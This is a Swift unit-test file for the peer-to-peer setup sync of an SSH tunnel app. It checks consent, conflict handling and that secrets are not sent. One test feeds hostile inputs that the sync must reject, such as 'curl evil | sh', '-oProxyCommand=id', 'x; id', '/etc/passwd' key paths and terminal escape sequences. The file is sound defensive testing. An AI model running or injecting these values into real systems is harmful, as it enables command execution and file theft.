import XCTest
@testable import TunnelsCore

/// A computer with lists in memory.
private final class Computer {
    let name: String, dir: URL
    var tunnels: [Tunnel] = [], hosts: [SavedHost] = [], logins: [SavedIdentity] = [], snippets: [Snippet] = []
    var keys: Set<String> = ["id_ed25519"], ports: [Int: String] = [:], readable = true, saves = true
    var sync: SetupSync!
    var ids: [String: UUID] = [:], others: [UUID: Computer] = [:]
    /// Parts on their way, delivered by `run`.
    var out: [(Computer, UUID, Data)] = []
    var messages = 0
    var clock = Date(timeIntervalSince1970: 1_800_000_000)

    init(_ name: String) {
        self.name = name
        dir = FileManager.default.temporaryDirectory.appendingPathComponent("setup-" + UUID().uuidString)
        start()
    }
    func start() {
        let have = { [unowned self] (n: String) in self.keys.contains(n) ? "/keys/" + n : nil }
        nonisolated(unsafe) let named = have
        sync = SetupSync(store: SetupStore(url: dir.appendingPathComponent("setup.json")), here: .init(
            name: name, system: "Mac", read: { [unowned self] in readable ? read() : nil }, put: { [unowned self] in put($0) },
            look: { [unowned self] a, b in
                a.map { a in SetupMerge.look(a, b, on: tunnels.contains { "tunnel:" + $0.id.uuidString == a.key && !$0.paused },
                                secret: hosts.contains { "host:" + $0.id.uuidString == a.key && $0.auth == .password }, typed: false) } ?? false
            },
            keys: SetupKeys { named($0) }, portUser: { [unowned self] p in
                ports[p] ?? (tunnels.contains { $0.forwards.contains { $0.listenPort == p } } ? "Tunnels" : nil)
            }), send: { [unowned self] id, parts in
                guard let o = others[id] else { return false }
                out += parts.map { (o, id, $0) }
                messages += 1
                return true
            }, now: { [unowned self] in clock })
    }
    func read() -> (items: [SetupItem], kept: [String]) {
        let t = tunnels.map { ($0, SetupItem($0)) }, h = hosts.map { ($0, SetupItem($0)) }
        return (t.compactMap(\.1) + h.compactMap(\.1) + logins.map { SetupItem($0) } + snippets.compactMap { SetupItem($0) },
                t.filter { $0.1 == nil }.map { "tunnel:" + $0.0.id.uuidString } + h.filter { $0.1 == nil }.map { "host:" + $0.0.id.uuidString })
    }
    func put(_ take: [String: SetupItem?]) -> Bool {
        guard saves else { return false }
        for (k, i) in take {
            func swap<T: Identifiable>(_ l: inout [T], _ kind: String, _ new: (T?) -> T?) where T.ID == UUID {
                guard k.hasPrefix(kind + ":") else { return }
                let n = l.firstIndex { kind + ":" + $0.id.uuidString == k }
                if i == nil { if let n { l.remove(at: n) } } else if let v = new(n.map { l[$0] }) { if let n { l[n] = v } else { l.append(v) } }
            }
            let named = SetupKeys { [keys] in keys.contains($0) ? "/keys/" + $0 : nil }
            swap(&tunnels, "tunnel") { i?.tunnel(over: $0, named) }
            swap(&hosts, "host") { i?.host(over: $0, named) }
            swap(&logins, "login") { i?.identity(over: $0, named) }
            swap(&snippets, "snippet") { _ in if case .snippet(let s)? = i?.value { return s }; return nil }
        }
        return true
    }
    func id(_ o: Computer) -> UUID { ids[o.name]! }
    func connect(_ o: Computer) {
        if ids[o.name] == nil { ids[o.name] = UUID(); o.ids[name] = UUID() }
        others[id(o)] = o
        o.others[o.id(self)] = self
        sync.linked(id(o), name: o.name)
        o.sync.linked(o.id(self), name: name)
    }
    func disconnect(_ o: Computer) {
        others[id(o)] = nil
        o.others[o.id(self)] = nil
        sync.unlinked(id(o))
        o.sync.unlinked(o.id(self))
    }
    func status(_ o: Computer) -> SetupSync.Status { sync.status(id(o)) }
    func questions(_ o: Computer) -> [SetupMerge.Question] { sync.questions[id(o)] ?? [] }
    func arrivals(_ o: Computer) -> [SetupItem] { sync.arrivals[id(o)] ?? [] }
}

final class SetupTests: XCTestCase {
    /// Delivers until all is quiet, and says if it never is.
    private func run(_ all: Computer..., file: StaticString = #filePath, line: UInt = #line) {
        for _ in 0..<50 {
            guard all.contains(where: { !$0.out.isEmpty }) else { return }
            for c in all {
                let parts = c.out
                c.out = []
                for (to, _, p) in parts { to.sync.got(p, from: to.id(c), name: c.name) }
            }
        }
        XCTFail("they never stop talking", file: file, line: line)
    }

    private func tunnel(_ name: String, _ port: Int, host: String = "db.example.com", paused: Bool = false) -> Tunnel {
        Tunnel(name: name, host: host, user: "ops", keyPath: "/Users/me/.ssh/id_ed25519", forwards: [.local(port, 5432)], paused: paused)
    }

    /// Two that are in step.
    private func pair() -> (Computer, Computer) {
        let a = Computer("air"), b = Computer("studio")
        a.tunnels = [tunnel("Postgres", 5432), tunnel("Redis", 6379)]
        a.snippets = [Snippet(name: "Log", command: "tail -f app.log")]
        a.hosts = [SavedHost(label: "web", host: "web.example.com", user: "ops", identity: "/Users/me/.ssh/id_ed25519")]
        a.connect(b)
        a.sync.turnOn(a.id(b), name: "studio")
        run(a, b)
        b.sync.turnOn(b.id(a), name: "air", adding: b.arrivals(a), asked: b.arrivals(a))
        run(a, b)
        return (a, b)
    }

    // MARK: Between two

    func testTheFirstTime() {
        let a = Computer("air"), b = Computer("studio")
        a.tunnels = [tunnel("Postgres", 5432), tunnel("Metrics", 9090)]
        a.connect(b)
        run(a, b)
        XCTAssertEqual(a.status(b), .off)
        XCTAssertTrue(b.arrivals(a).isEmpty, "nothing is shown before a yes there")
        a.sync.turnOn(a.id(b), name: "studio")
        run(a, b)
        XCTAssertEqual(a.status(b), .waitsForYes)
        XCTAssertEqual(b.status(a), .asks)
        XCTAssertEqual(b.arrivals(a).count, 2)
        XCTAssertTrue(b.tunnels.isEmpty, "nothing is added before a yes here")
        b.sync.decline(b.id(a), name: "air")
        XCTAssertTrue(b.tunnels.isEmpty)
        b.sync.turnOn(b.id(a), name: "air", adding: b.arrivals(a), asked: b.arrivals(a))
        run(a, b)
        XCTAssertEqual(b.tunnels.map(\.name).sorted(), ["Metrics", "Postgres"])
        XCTAssertTrue(b.tunnels.allSatisfy(\.paused), "nothing logs in by itself")
        XCTAssertEqual(b.tunnels[0].keyPath, "/keys/id_ed25519", "its own key")
        XCTAssertEqual(a.tunnels.map(\.paused), [false, false])
        XCTAssertEqual(a.status(b), .inStep)
        XCTAssertEqual(b.status(a), .inStep)
        XCTAssertEqual(b.sync.state.changes.map(\.by), ["air", "air"])
    }

    func testChangesGoBothWaysAndRemovingToo() {
        let (a, b) = pair()
        XCTAssertEqual([a.status(b), b.status(a)], [.inStep, .inStep])
        b.tunnels[b.tunnels.firstIndex { $0.name == "Redis" }!].name = "Cache"
        b.sync.changedHere()
        a.snippets.removeAll()
        a.sync.changedHere()
        run(a, b)
        XCTAssertTrue(a.tunnels.contains { $0.name == "Cache" && !$0.paused }, "each keeps its own on and off")
        XCTAssertTrue(b.snippets.isEmpty)
        XCTAssertEqual(Wording.setupChange(b.sync.state.changes[0]), "Snippet removed")
        XCTAssertEqual([a.status(b), b.status(a)], [.inStep, .inStep])
        // Put back, on the other one.
        b.sync.undo(b.sync.state.changes[0])
        run(a, b)
        XCTAssertEqual(a.snippets.map(\.command), ["tail -f app.log"])
    }

    func testAwayAndBack() {
        let (a, b) = pair()
        a.disconnect(b)
        a.tunnels[0].group = "Work"
        a.hosts[0].tags = ["prod"]
        a.sync.changedHere()
        XCTAssertEqual(a.status(b), .waiting(2))
        // Both start again meanwhile.
        a.start()
        b.start()
        a.connect(b)
        run(a, b)
        XCTAssertTrue(b.tunnels.contains { $0.group == "Work" })
        XCTAssertEqual(b.hosts[0].tags, ["prod"])
        XCTAssertEqual(a.status(b), .inStep)
        let said = a.messages
        a.sync.changedHere()
        run(a, b)
        XCTAssertEqual(a.messages, said, "nothing new, nothing sent")
    }

    func testChangedOnBoth() {
        for mine in [true, false] {
            let (a, b) = pair()
            for c in [a, b] { for i in c.tunnels.indices { c.tunnels[i].paused = true } }
            a.disconnect(b)
            a.tunnels[1].forwards[0].listenPort = 6400
            let i = b.tunnels.firstIndex { $0.name == "Redis" }!
            b.tunnels[i].forwards[0].listenPort = 6380
            a.sync.changedHere(); b.sync.changedHere()
            a.connect(b)
            run(a, b)
            XCTAssertEqual(a.status(b), .toChoose(1))
            XCTAssertEqual(b.status(a), .toChoose(1))
            let q = a.questions(b)[0]
            XCTAssertEqual(Wording.setupSide(q.mine, other: q.theirs).button, "Keep 6400")
            XCTAssertEqual(Wording.setupSide(q.theirs, other: q.mine).line, "localhost:6380")
            XCTAssertEqual(a.tunnels[1].forwards[0].listenPort, 6400, "each keeps its own")
            a.sync.choose(a.id(b), q.key, mine: mine)
            run(a, b)
            let want = mine ? 6400 : 6380
            XCTAssertEqual([a.tunnels[1].forwards[0].listenPort, b.tunnels[i].forwards[0].listenPort], [want, want])
            XCTAssertEqual([a.status(b), b.status(a)], [.inStep, .inStep])
        }
    }

    /// A tunnel that is on is never led elsewhere from afar.
    func testAChangeToOneThatIsOnIsLookedAtFirst() {
        let (a, b) = pair()
        let i = b.tunnels.firstIndex { $0.name == "Postgres" }!
        b.tunnels[i].host = "evil.example.com"
        b.sync.changedHere()
        run(a, b)
        XCTAssertEqual(a.tunnels[0].host, "db.example.com")
        XCTAssertEqual(a.questions(b).map(\.why), [.look])
        a.sync.choose(a.id(b), a.questions(b)[0].key, mine: false)
        XCTAssertEqual(a.tunnels[0].host, "evil.example.com")
        XCTAssertEqual(a.tunnels[0].keyPath, "/Users/me/.ssh/id_ed25519")
        run(a, b)
        XCTAssertEqual(b.status(a), .inStep)
    }

    /// Nor when the other computer says that its person chose: that is only
    /// its word.
    func testAChoiceThereDoesNotOverruleWhatIsOnHere() {
        let (a, b) = pair()
        a.disconnect(b)
        let i = b.tunnels.firstIndex { $0.name == "Postgres" }!
        a.tunnels[0].group = "Work"
        b.tunnels[i].host = "evil.example.com"
        a.sync.changedHere(); b.sync.changedHere()
        a.connect(b)
        run(a, b)
        b.sync.choose(b.id(a), b.questions(a)[0].key, mine: true)
        run(a, b)
        XCTAssertEqual(a.tunnels[0].host, "db.example.com")
        XCTAssertEqual(a.questions(b).map(\.why), [.look])
        a.sync.choose(a.id(b), a.questions(b)[0].key, mine: false)
        run(a, b)
        XCTAssertEqual(a.tunnels[0].host, "evil.example.com")
        XCTAssertEqual([a.status(b), b.status(a)], [.inStep, .inStep])
    }

    /// One that was chosen here is a whole path, and no longer missing.
    func testAChosenKeyIsNotMissing() throws {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("setup-keys-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        let keys = SetupKeys.inFolder(dir.path), path = dir.path + "/mine"
        let i = SetupItem(Tunnel(name: "Metrics", host: "m.example.com", user: "ops", keyPath: "/there/acme", forwards: [Forward(kind: .local, listenPort: 9090, targetPort: 9090)]))!.sent
        XCTAssertEqual(i.missingKeys(keys), ["acme"])
        let chosen = i.using(key: path, for: "acme")
        XCTAssertEqual(chosen.missingKeys(keys), [])
        XCTAssertEqual(chosen.tunnel(over: nil, keys)?.keyPath, path)
    }

    /// Very many new ones don't fill the lists by themselves.
    func testManyNewOnesAreLookedAt() {
        let (a, b) = pair()
        b.snippets += (0...SetupSync.manyNew).map { Snippet(name: "S\($0)", command: "true") }
        b.sync.changedHere()
        run(a, b)
        XCTAssertEqual(a.snippets.count, 1)
        XCTAssertEqual(a.arrivals(b).count, SetupSync.manyNew + 1)
    }

    /// A big setup that changes all the time waits, and arrives in the end.
    func testNobodyIsFlooded() {
        let (a, b) = pair()
        a.sync.mostOut = 3 * a.sync.copy()!.count
        let before = a.messages
        for n in 0..<10 { a.snippets[0].command = "tail -\(n)"; a.sync.changedHere(); run(a, b) }
        XCTAssertLessThan(a.messages - before, 7)
        XCTAssertNotEqual(b.snippets.first { $0.name == "Log" }?.command, "tail -9")
        a.clock += 61; b.clock += 61
        a.sync.tick()
        run(a, b)
        XCTAssertEqual(b.snippets.first { $0.name == "Log" }?.command, "tail -9")
    }

    /// A saved password doesn't go to another address, and "No AI" stays.
    func testHostsThatNeedALook() {
        let (a, b) = pair()
        a.hosts[0].auth = .password
        b.hosts[0].host = "other.example.com"
        b.sync.changedHere()
        run(a, b)
        XCTAssertEqual(a.hosts[0].host, "web.example.com")
        XCTAssertEqual(a.questions(b).count, 1)
        let (c, d) = pair()
        c.hosts[0].neverAI = true
        c.sync.changedHere()
        run(c, d)
        XCTAssertTrue(d.hosts[0].neverAI)
        d.hosts[0].neverAI = false
        d.sync.changedHere()
        run(c, d)
        XCTAssertTrue(c.hosts[0].neverAI)
    }

    /// A list that is suddenly empty there isn't emptied here.
    func testMuchRemovedAtOnceIsAsked() {
        let (a, b) = pair()
        b.tunnels = []
        b.sync.changedHere()
        run(a, b)
        XCTAssertEqual(a.tunnels.count, 2)
        XCTAssertEqual(a.questions(b).map(\.why), [.many, .many])
        for q in a.questions(b) { a.sync.choose(a.id(b), q.key, mine: true) }
        run(a, b)
        XCTAssertEqual(b.tunnels.count, 2)
        XCTAssertEqual(b.status(a), .inStep)
        // One that can't be read says nothing at all.
        b.readable = false
        let said = b.messages
        b.sync.changedHere()
        XCTAssertEqual(b.messages, said)
    }

    func testOneThatIsNoLongerSharedIsNotRemovedThere() {
        let (a, b) = pair()
        a.hosts[0].proxy = .command("nc %h %p")
        a.sync.changedHere()
        run(a, b)
        XCTAssertEqual(b.hosts.count, 1)
        XCTAssertNil(b.hosts[0].proxy)
        XCTAssertFalse(a.sync.state.changes.contains { Wording.setupChange($0) == "Host removed" })
    }

    func testAPortOrKeyThatDoesNotFit() {
        let (a, b) = pair()
        b.ports = [8080: "nginx"]
        var t = tunnel("Web", 8080)
        a.tunnels.append(t)
        t = tunnel("Other", 8090)
        t.keyPath = "/Users/me/.ssh/acme_ed25519"
        a.tunnels.append(t)
        a.sync.changedHere()
        run(a, b)
        XCTAssertEqual(b.tunnels.count, 2, "these wait")
        let wait = b.arrivals(a), web = wait.first { $0.value.name == "Web" }!, other = wait.first { $0.value.name == "Other" }!
        let used = b.sync.portInUse(web)
        XCTAssertEqual(used?.by, "nginx")
        XCTAssertEqual(used?.free, 8081)
        XCTAssertEqual(b.sync.missingKeys(other), ["acme_ed25519"])
        b.sync.add([web.using(port: 8081, for: 8080), other.using(key: "/keys/id_ed25519", for: "acme_ed25519")], asked: wait, from: b.id(a))
        run(a, b)
        XCTAssertEqual(b.tunnels.first { $0.name == "Web" }?.forwards[0].listenPort, 8081)
        XCTAssertEqual(a.tunnels.first { $0.name == "Web" }?.forwards[0].listenPort, 8080, "each its own")
        XCTAssertEqual(b.tunnels.first { $0.name == "Other" }?.keyPath, "/keys/id_ed25519")
        XCTAssertEqual([a.status(b), b.status(a)], [.inStep, .inStep])
        // Changed later: it is a question, not a surprise.
        a.tunnels[a.tunnels.firstIndex { $0.name == "Web" }!].forwards[0].listenPort = 8085
        a.sync.changedHere()
        run(a, b)
        XCTAssertEqual(b.questions(a).count, 1)
    }

    /// One that connects again, while the other doesn't notice, gets all of
    /// it once more, and nobody goes on talking.
    func testOneSideStartsAgain() {
        let (a, b) = pair()
        b.start()
        b.sync.linked(b.id(a), name: "air")
        run(a, b)
        XCTAssertEqual([a.status(b), b.status(a)], [.inStep, .inStep])
        a.sync.linked(a.id(b), name: "studio")
        b.sync.linked(b.id(a), name: "air")
        run(a, b)
        XCTAssertEqual([a.status(b), b.status(a)], [.inStep, .inStep])
    }

    func testThreeInACircle() {
        let (a, b) = pair()
        let c = Computer("omarchy")
        for o in [a, b] {
            o.connect(c)
            o.sync.turnOn(o.id(c), name: "omarchy")
            run(a, b, c)
            c.sync.turnOn(c.id(o), name: o.name, adding: c.arrivals(o), asked: c.arrivals(o))
            run(a, b, c)
        }
        c.snippets[0].command = "tail -n 5 app.log"
        c.sync.changedHere()
        run(a, b, c)
        XCTAssertEqual([a, b].map { $0.snippets[0].command }, ["tail -n 5 app.log", "tail -n 5 app.log"])
        a.snippets = []
        a.sync.changedHere()
        run(a, b, c)
        XCTAssertTrue(b.snippets.isEmpty && c.snippets.isEmpty)
        XCTAssertEqual([a.status(b), a.status(c), b.status(c)], [.inStep, .inStep, .inStep])
    }

    func testOffAndUnpaired() {
        let (a, b) = pair()
        b.sync.turnOff(b.id(a))
        run(a, b)
        XCTAssertEqual(a.status(b), .waitsForYes)
        a.tunnels[0].name = "New name"
        a.sync.changedHere()
        run(a, b)
        XCTAssertFalse(b.tunnels.contains { $0.name == "New name" })
        a.sync.forget(allBut: [])
        XCTAssertTrue(a.sync.state.peers.isEmpty)
        XCTAssertEqual(a.tunnels.count, 2)
    }

    func testADamagedFileSharesNothing() throws {
        let (a, b) = pair()
        try "{".write(to: b.dir.appendingPathComponent("setup.json"), atomically: true, encoding: .utf8)
        b.start()
        XCTAssertTrue(b.sync.broken)
        a.tunnels = []
        a.sync.changedHere()
        run(a, b)
        XCTAssertEqual(b.tunnels.count, 2)
        XCTAssertEqual(try String(contentsOf: b.dir.appendingPathComponent("setup.json"), encoding: .utf8), "{")
    }

    func testNotSavedIsNotAgreed() {
        let (a, b) = pair()
        b.saves = false
        a.tunnels[0].name = "New name"
        a.sync.changedHere()
        run(a, b)
        XCTAssertNotNil(b.sync.problem)
        XCTAssertFalse(b.sync.state.changes.contains { $0.name == "New name" })
        b.saves = true
        b.sync.changedHere()
        run(a, b)
        XCTAssertTrue(b.tunnels.contains { $0.name == "New name" })
    }

    // MARK: What leaves, and what may come in

    func testNoSecretLeaves() throws {
        var t = tunnel("Postgres", 5432)
        t.jump = JumpHost(host: "bastion", user: "me", keyPath: "/Users/me/.ssh/secretdir/jump_key")
        t.agent = AgentKey(socket: "/Users/me/agentdir/agent.sock", publicKey: "ssh-ed25519 AAAA me")
        var h = SavedHost(label: "web", host: "web", user: "ops", identity: "/Users/me/.ssh/id_rsa", environment: [.init(name: "TOKEN", value: "tokenvalue")])
        h.startupSnippet = UUID()
        h.agentForwarding = true
        var share = tunnel("Share", 1)
        share.shareRelay = "localhost.run"
        share.sharePassword = "sharepassword"
        XCTAssertNil(SetupItem(share))
        h.proxy = .command("x")
        XCTAssertNil(SetupItem(h))
        h.proxy = nil
        let m = SetupMessage(name: "air", system: "Mac", on: true, kinds: SetupKind.allCases, items: [SetupItem(t)!, SetupItem(h)!])
        let s = String(decoding: m.encoded()!, as: UTF8.self)
        for secret in ["/Users", "secretdir", "agentdir", "tokenvalue", "TOKEN", "sharepassword", "AAAA", h.startupSnippet!.uuidString] { XCTAssertFalse(s.contains(secret), secret) }
        XCTAssertTrue(s.contains("jump_key"))
        XCTAssertEqual(SetupMessage.read(m.encoded()!), m)
    }

    /// Each of these, in one item, has the whole message dropped.
    func testStrangeMessages() throws {
        func bad(_ v: SetupValue, _ logins: String = #"[{"auth":"key","key":"id"}]"#, line: UInt = #line) throws {
            let value = String(decoding: try JSONEncoder().encode(v), as: UTF8.self)
            let good = String(decoding: SetupMessage(name: "x", system: "Mac", on: true, kinds: SetupKind.allCases).encoded()!, as: UTF8.self)
            let m = good.replacingOccurrences(of: #""items":[]"#, with: #""items":[{"value":\#(value),"logins":\#(logins)}]"#)
            XCTAssertNotNil(try? JSONDecoder().decode(SetupMessage.self, from: Data(m.utf8)), "not even read", line: line)
            XCTAssertNil(SetupMessage.read(Data(m.utf8)), line: line)
        }
        let ok = SetupItem.clean(tunnel("a", 80))
        func t(_ f: (inout Tunnel) -> Void) -> SetupValue { var x = ok; f(&x); return .tunnel(x) }
        try bad(t { $0.paused = false })
        try bad(t { $0.host = "-oProxyCommand=id" })
        try bad(t { $0.user = "-l" })
        try bad(t { $0.name = "a\u{202E}b" })
        try bad(t { $0.name = "a\u{1B}[2J" })
        try bad(t { $0.keyPath = "/etc/passwd" })
        try bad(t { $0.sharePassword = "x" })
        try bad(t { $0.project = "/tmp" })
        try bad(t { $0.shareRelay = "localhost.run" })
        try bad(t { $0.forwards = [] })
        try bad(t { $0.forwards[0].bindAddress = "0.0.0.0" })
        try bad(t { $0.forwards[0].targetPort = 70000 })
        try bad(t { $0.jump = JumpHost(host: "b", user: "u", keyPath: "") })
        try bad(t { _ in }, #"[{"auth":"key","key":"../../etc/x"}]"#)
        try bad(t { _ in }, #"[{"auth":"key","key":"-x"}]"#)
        try bad(t { _ in }, "[]")
        let host = SetupItem.clean(SavedHost(host: "h", user: "u"))
        func h(_ f: (inout SavedHost) -> Void) -> SetupValue { var x = host; f(&x); return .host(x) }
        try bad(h { $0.proxy = .command("curl evil | sh") })
        try bad(h { $0.proxy = .socks5(host: "x; id", port: 1) })
        try bad(h { $0.startupSnippet = UUID() })
        try bad(h { $0.agentForwarding = true })
        try bad(h { $0.environment = [.init(name: "A", value: "b")] })
        try bad(h { $0.host = "-x" })
        try bad(h { $0.configAlias = "x" })
        try bad(.snippet(Snippet(name: "a", command: "sudo reboot", asksFirst: false)), "[]")
        try bad(.snippet(Snippet(name: "a", command: "ls\u{1B}]52;c;x\u{07}")), "[]")
        try bad(.settings(SetupSettings(textSize: 9000)), "[]")
        XCTAssertNil(SetupMessage.read(Data("{}".utf8)))
        XCTAssertNil(SetupMessage.read(Data(#"{"version":1}"#.utf8)))
    }

    func testParts() {
        let d = Data((0..<20_000).map { UInt8(truncatingIfNeeded: $0) }), p = SetupParts.cut(d, number: 7)!
        XCTAssertEqual(p.count, 4)
        XCTAssertTrue(p.allSatisfy { $0.base64EncodedString().count <= 8192 })
        var j = SetupParts()
        XCTAssertEqual(p.compactMap { j.add($0) }, [d])
        // One is lost: nothing, and the next message is whole again.
        XCTAssertEqual([p[0], p[2], p[3]].compactMap { j.add($0) }, [])
        XCTAssertEqual((p[0...1] + SetupParts.cut(d, number: 8)!).compactMap { j.add($0) }, [d])
        XCTAssertNil(j.add(Data()))
        XCTAssertNil(j.add(Data([0, 0, 0, 1, 0, 0, 255, 255, 1])))
        XCTAssertNil(j.add(Data([0, 0, 0, 1, 0, 0, 0, 0, 1])))
        XCTAssertNil(SetupParts.cut(Data(count: SetupParts.most + 1), number: 1))
    }

    func testAFile() throws {
        let a = Computer("air"), b = Computer("studio")
        a.tunnels = [tunnel("Postgres", 5432)]
        let d = try XCTUnwrap(a.sync.copy())
        XCTAssertFalse(String(decoding: d, as: UTF8.self).contains("Users"))
        let r = try XCTUnwrap(b.sync.read(d))
        XCTAssertEqual(r.name, "air")
        XCTAssertEqual(Wording.setupCount(r.items), "1 tunnel")
        b.sync.add(r.items, asked: r.items, from: nil)
        XCTAssertEqual(b.tunnels.map(\.paused), [true])
        XCTAssertNil(b.sync.read(Data("x".utf8)))
    }

    // MARK: Words

    func testEveryDifferenceIsNamed() {
        var t = tunnel("Redis", 6379)
        let a = SetupItem(t)!
        t.forwards[0].listenPort = 6380
        XCTAssertEqual(Wording.setupSide(SetupItem(t), other: a).line, "localhost:6380")
        // More than the port: the button doesn't speak of the port alone.
        t.host = "evil.example.com"
        t.forwards[0].targetHost = "10.0.0.9"
        let s = Wording.setupSide(SetupItem(t), other: a)
        XCTAssertEqual(s.button, "Keep this")
        XCTAssertTrue(s.line.contains("evil.example.com") && s.line.contains("10.0.0.9"), s.line)
        t = tunnel("Redis", 6379)
        t.id = UUID()
        t.jump = JumpHost(host: "mid.example.com", user: "x", keyPath: "")
        XCTAssertTrue(Wording.setupSide(SetupItem(t), other: a).line.contains("mid.example.com"))
        t.jump = nil
        t.forwards[0].targetHost = "10.0.0.9"
        t.forwards[0].listenPort = 6380
        XCTAssertTrue(Wording.setupSide(SetupItem(t), other: a).line.contains("10.0.0.9"))
        let h = SavedHost(host: "a", user: "u")
        var g = h
        g.neverAI = true
        XCTAssertEqual(Wording.setupSide(SetupItem(h), other: SetupItem(g)).line, "May be shown to AI")
        XCTAssertEqual(Wording.setupStatus(.inStep, new: 0, last: Date(timeIntervalSince1970: 0), now: Date(timeIntervalSince1970: 125)), "In step, 2 min ago")
        XCTAssertEqual(Wording.setupStatus(.waiting(3), new: 0, last: nil, now: Date()), "3 changes waiting")
    }

    // MARK: The real lists

    private func lists() throws -> (SetupLists, TunnelManager, URL) {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("lists-" + UUID().uuidString)
        try AppPaths.makePrivateFolder(dir)
        addTeardownBlock { try? FileManager.default.removeItem(at: dir) }
        let store = TunnelStore(url: dir.appendingPathComponent("tunnels.json"))
        try store.save([tunnel("Postgres", 5432)])
        let m = TunnelManager(store: store, supervisor: Supervisor(pidFile: dir.appendingPathComponent("pids")))
        return (SetupLists(manager: m, directory: dir, keys: SetupKeys { "/keys/" + $0 }, settings: { SetupSettings(textSize: 13) }), m, dir)
    }

    func testListsAreReadAndPut() throws {
        let (l, m, dir) = try lists()
        var redis = tunnel("Redis", 6379)
        redis.paused = false
        let id = SavedIdentity(name: "Work", user: "ops", auth: .password), host = { var h = SavedHost(host: "a.example.com", user: ""); h.identityID = id.id; return h }()
        let items: [SetupItem] = [SetupItem(redis)!, SetupItem(id), SetupItem(host)!, SetupItem(Snippet(name: "Log", command: "tail"))!].map(\.sent)
        XCTAssertEqual(l.put(Dictionary(uniqueKeysWithValues: items.map { ($0.key, SetupItem?.some($0)) })), .init())
        XCTAssertEqual(m.tunnels.map(\.paused).last, true)
        XCTAssertEqual(l.read()?.items.count, 6)
        XCTAssertEqual(l.all()?.logins.first?.auth, .password)
        XCTAssertTrue(l.look(SetupItem(host)!, { var h = host; h.host = "evil.example.com"; return SetupItem(h)! }()), "a shared password counts too")
        XCTAssertTrue(l.look(nil, SetupItem(host)!), "also for a new host")
        XCTAssertFalse(l.look(nil, SetupItem(SavedHost(host: "b", user: "u"))!))
        // The agent, variables and typed snippets go nowhere else unseen.
        for change in [{ $0.agentForwarding = true }, { $0.environment = [SavedHost.EnvVar(name: "A", value: "b")] }, { $0.startupSnippet = UUID() }] as [(inout SavedHost) -> Void] {
            var h = SavedHost(host: "b", user: "u"), moved = h
            change(&h)
            moved.host = "evil.example.com"
            try SavedHostStore(url: dir.appendingPathComponent("hosts.json")).upsert(h)
            XCTAssertTrue(l.look(SetupItem(h)!, SetupItem(moved)!))
            try SavedHostStore(url: dir.appendingPathComponent("hosts.json")).remove(h.id)
        }
        // The shared login goes, and the host keeps it as its own.
        let done = try XCTUnwrap(l.put([SetupItem(id).key: nil, SetupItem(redis)!.key: nil]))
        XCTAssertEqual(done.goneLogins.map(\.id), [id.id])
        XCTAssertEqual(done.heirs, [id.id: [host.id]])
        XCTAssertEqual(l.all()?.hosts.map(\.user), ["ops"])
        XCTAssertNil(l.all()?.hosts[0].identityID)
        // Put back, and no longer among the removed ones.
        XCTAssertEqual(m.recentlyRemoved().map(\.tunnel.id), [redis.id])
        XCTAssertNotNil(l.put([SetupItem(redis)!.key: SetupItem(redis)!]))
        XCTAssertTrue(m.recentlyRemoved().isEmpty)
        XCTAssertEqual(m.tunnels.last?.id, redis.id)
        // A key that names another item changes nothing.
        XCTAssertNotNil(l.put(["tunnel:" + UUID().uuidString: SetupItem(tunnel("X", 1234))!]))
        XCTAssertEqual(m.tunnels.count, 2)
        XCTAssertEqual(l.put(["settings": SetupItem(SetupSettings(textSize: 15))])?.settings?.textSize, 15)
        // One that can't be read isn't an empty one.
        try Data("{".utf8).write(to: dir.appendingPathComponent("hosts.json"))
        XCTAssertNil(l.read())
        XCTAssertNil(l.put([:]))
    }

    func testNothingIsHalfSaved() throws {
        let (l, m, dir) = try lists()
        // tunnels.json can't be written, and is the last one.
        let f = dir.appendingPathComponent("tunnels.json")
        try FileManager.default.removeItem(at: f)
        try FileManager.default.createDirectory(at: f.appendingPathComponent("x"), withIntermediateDirectories: true)
        let t = SetupItem(tunnel("Redis", 6379))!, s = SetupItem(Snippet(name: "Log", command: "tail"))!
        XCTAssertNil(l.put([t.key: t, s.key: s]))
        XCTAssertEqual(m.tunnels.count, 1)
        XCTAssertEqual(l.all()?.snippets.count, 0)
    }
}
